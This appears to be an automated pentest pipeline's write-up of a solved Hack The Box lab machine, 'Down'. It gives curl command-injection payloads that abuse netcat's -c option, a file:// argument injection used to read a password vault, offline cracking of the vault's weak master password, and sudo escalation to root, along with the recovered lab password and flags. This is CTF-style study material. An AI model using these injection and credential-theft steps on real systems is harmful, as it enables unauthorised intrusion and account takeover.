# Down (HTB machine 666)

- **Difficulty** 33 (Easy), Linux
- **Started** 2026-11-26T11:47:20Z, IP `10.129.234.87`
- **ArTeX task** 32
- **User flag** `d4bc94b386ef7c8113698a8c4951cacd` — accepted
- **Root flag** `87bb9869a311b8abb5fb4d3c7248fdcb` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 161 blobs referencing `10.129.234.87`.
- ArTeX task `32`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Unauthenticated OS command execution as www-data on HTB Down (10.129.234.87:80): the expertmode=tcp port POST parameter is intval()-validated but the raw … (finding #60, `OS Command Injection`)
  - **high** — HTB Down local privilege escalation: /home/aleks/.local/share/pswm/pswm is world-readable and its pswm master password is the dictionary word 'flower' … (finding #61, `Insecure Credential Storage / Privilege Escalation`)
  - **high** — Aleks's pswm password vault (world-readable /home/aleks/.local/share/pswm/pswm, mode 664) is protected only by the weak master password 'flower'; decrypting it … (finding #62, `credential-exposure -> privilege-escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: http://10.129.234.87/index.php?expertmode=tcp (POST parameters ip, port). (finding #60)
- The same class of defect also affects the default mode's url parameter (escapeshellcmd("/usr/bin/curl -s $url")); it is used below only as the read-back channel and is reported separately — not merged into this finding. (finding #60)
- Software: PHP application in /var/www/html/index.php; /usr/bin/nc = netcat-traditional v1.10-47 (-c/-e options present). (finding #60)
- Version note: verification was performed on the live instance; no other versions tested. (finding #60)
- Duplicate check: list_task_findings shows only this one finding (node 436 / record 60) on task 32, so this report is not a duplicate; the url/file:// argument-injection flaw seen during the same work is a distinct root cause and is not folded in here. (finding #60)
- Target: 10.129.234.87 — SSH 22/tcp (public), HTTP 80/tcp (web app providing the file-read primitive), Linux, aleks uid 1000. (finding #61)
- Vulnerable object: /home/aleks/.local/share/pswm/pswm (-rw-rw-r--, parent dirs drwxrwxr-x), the Julynx/pswm password-manager vault. (finding #61)
- Credential of record: aleks / 1uY3w22uc-Wr{xNHR~+E, valid for SSH and sudo. (finding #61)
- Feature: pswm default file mode + use of a dictionary master password + password reuse between the login and the privilege boundary. (finding #61)
- Asset: HTB Down, 10.129.234.87 (Linux; SSH/22, HTTP/80). (finding #62)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #60 (critical, `OS Command Injection`) — Unauthenticated OS command execution as www-data on HTB Down (10.129.234.87:80): the expertmode=tcp port POST parameter is intval()-validated but the raw string is interpolated …**
- **Attack path:** On HTB "Down" (10.129.234.87:80), the TCP-check mode index.php?expertmode=tcp validates the port parameter only via intval() but interpolates the raw port string into escapeshellcmd("/usr/bin/nc -vz $ip $port"). Because escapeshellcmd() does not escape spaces, an attacker can append extra arguments to /usr/bin/nc (netcat-traditional 1.10-47, which supports -c/-e), giving unauthenticated arbitrary OS command execution as www-data.
- **Reproduction / commands:** (1) Send the injected port. ip must be a valid IP (127.0.0.1 works, the loopback SSH port is open so nc -z connects and then executes the -c payload). port must begin with a non-zero integer so intval()/filter_var() accept it. curl -s --noproxy '*' \ … (2) Read the command output back (the file must be readable by www-data; the sibling url argument-injection flaw supports file://): curl -s --noproxy '*' \ http://10.129.234.87/index.php Returns uid=33(www-data) gid=33(www-data) groups=33(www-data). (3) Generalize: replace id>/tmp/ncproof4 with any command, e.g. port=22 -c ls${IFS}-la${IFS}/home>/tmp/lh (${IFS} avoids spaces being re-split by the outer shell), then read /tmp/lh. An earlier equivalent payload was port=80 -c id>/tmp/ok, which likewise answered "It is …

**Finding #61 (high, `Insecure Credential Storage / Privilege Escalation`) — HTB Down local privilege escalation: /home/aleks/.local/share/pswm/pswm is world-readable and its pswm master password is the dictionary word 'flower', exposing aleks's password …**
- **Attack path:** On HTB host "Down" (10.129.234.87) the pswm password-manager vault at /home/aleks/.local/share/pswm/pswm is created mode -rw-rw-r-- (world-readable) inside world-traversable directories, and the vault's master password is the dictionary word flower. Decrypting the vault offline yields user aleks's account password 1uY3w22uc-Wr{xNHR~+E, which is also his sudo password — giving full root. The vault was reached from the unauthenticated www-data context using the file-read primitive of the same web application (see the separate OS-command-injection finding #60, node 436).
- **Reproduction / commands:** (1) Read the vault from the web-facing www-data context using the app's url parameter file-read primitive (second file:// URL after a dummy URL): curl -s --noproxy '*' --data-urlencode \ "url=http://10.129.234.87/404 file:///home/aleks/.local/share/pswm/pswm" \ … (2) Decrypt offline. pswm (Julynx) uses cryptocode: scrypt(N=2^14, r=8, p=1) key derivation + AES-GCM, the four *-separated base64 fields being ciphertext, salt, nonce, tag. Save the string to pswm.dat and run: python3 bf.py # see PoC section # -> FOUND: flower Plaintext … (3) Log in as aleks over SSH with the recovered password (ssh binary is absent in the container, so paramiko is used): python3 - <<'EOF' pw='1uY3w22uc-Wr{xNHR~+E' c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy()) c.connect('10.129.234.87' … (4) Result: id → uid=1000(aleks) … 27(sudo),110(lxd); sudo → uid=0(root); cat /root/root.txt → <hex omitted>.

**Finding #62 (high, `credential-exposure -> privilege-escalation`) — Aleks's pswm password vault (world-readable /home/aleks/.local/share/pswm/pswm, mode 664) is protected only by the weak master password 'flower'; decrypting it recovers aleks's …**
- **Attack path:** /home/aleks/.local/share/pswm/pswm (pswm v1.5 vault, mode 0664, directory traversable) is readable by any local user, and the vault's integrity/confidentiality rests entirely on a single dictionary-word master password flower. Decrypting it yields aleks's system password 1uY3w22uc-Wr{xNHR~+E; aleks is a full password-authenticated sudoer, so the chain ends in a root shell and /root/root.txt.
- **Reproduction / commands:** (1) Read the vault as www-data using the app's curl argument injection (no shell needed): (2) Save the ciphertext and decrypt it offline with the recovered master password flower: (3) Log in over SSH as aleks with the decrypted password 1uY3w22uc-Wr{xNHR~+E} (paramiko was used because the ssh binary is absent in the operator container). (4) Escalate: printf '%s\n' '1uY3w22uc-Wr{xNHR~+E' | sudo -S -k -p '' sh -c 'id; cat /root/root.txt' → uid=0(root) … and the root flag.

### Privilege escalation

- **Finding #61 (high) — HTB Down local privilege escalation: /home/aleks/.local/share/pswm/pswm is world-readable and its pswm master password is the dictionary word …:** On HTB host "Down" (10.129.234.87) the pswm password-manager vault at /home/aleks/.local/share/pswm/pswm is created mode -rw-rw-r-- (world-readable) inside world-traversable directories, and the vault's master password is the dictionary word flower. Decrypting the vault offline yields user aleks's account password 1uY3w22uc-Wr{xNHR~+E, which is also his sudo password — giving full root. The vault was reached from the unauthenticated www-data context using the file-read …
- **Finding #62 (high) — Aleks's pswm password vault (world-readable /home/aleks/.local/share/pswm/pswm, mode 664) is protected only by the weak master password 'flower' …:** /home/aleks/.local/share/pswm/pswm (pswm v1.5 vault, mode 0664, directory traversable) is readable by any local user, and the vault's integrity/confidentiality rests entirely on a single dictionary-word master password flower. Decrypting it yields aleks's system password 1uY3w22uc-Wr{xNHR~+E; aleks is a full password-authenticated sudoer, so the chain ends in a root shell and /root/root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 666).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=32` has status `done`, completed `2026-11-26T12:04:24.598832+00:00`.
- Findings recorded for this task: 3 (finding IDs #60, #61, #62).
- Measured impact recorded in finding reports: #60: Command execution confirmed live: id output written to /tmp/ncproof4 and read back as uid=33(www-data) gid=33(www-data) groups=33(www-data) — 1/1 payloads of the working form succeeded. 4/4 distinct commands whose output was collected returned non-empty data: id, ls -la /home … | #61: Executed live against the target, end-to-end: 1 of 1 vault files readable from the www-data context (/home/aleks/.local/share/pswm/pswm, 151 bytes, mode rw-rw-r--). Master password recovered in 1 of 96 candidate guesses tried (a small hand-built list on the 2nd pass; flower …

### Source references

- Queue entry: `notes/queue.json` (id 666, slug `down-666`, state `solved`, retired `true`).
- Task record: `data/tasks/32/` (24 files; task name `HTB Down (10.129.234.87)`).
- Local ARTEX task DB findings: #60, #61, #62.
- Captured transcripts: `data/transcripts/conv-61.jsonl`, `data/transcripts/conv-62.jsonl`, `data/transcripts/conv-63.jsonl`, `data/transcripts/exp32-planner.jsonl`, `data/transcripts/exp32-worker-i429.jsonl`, `data/transcripts/exp32-worker-i437.jsonl`, `data/transcripts/exp32-worker-i444.jsonl`, `data/transcripts/exp32-worker-i446.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 161 blobs referencing `10.129.234.87`.
- Historical ARTEX run log: `.work/logs/box-666.log` (main checkout).
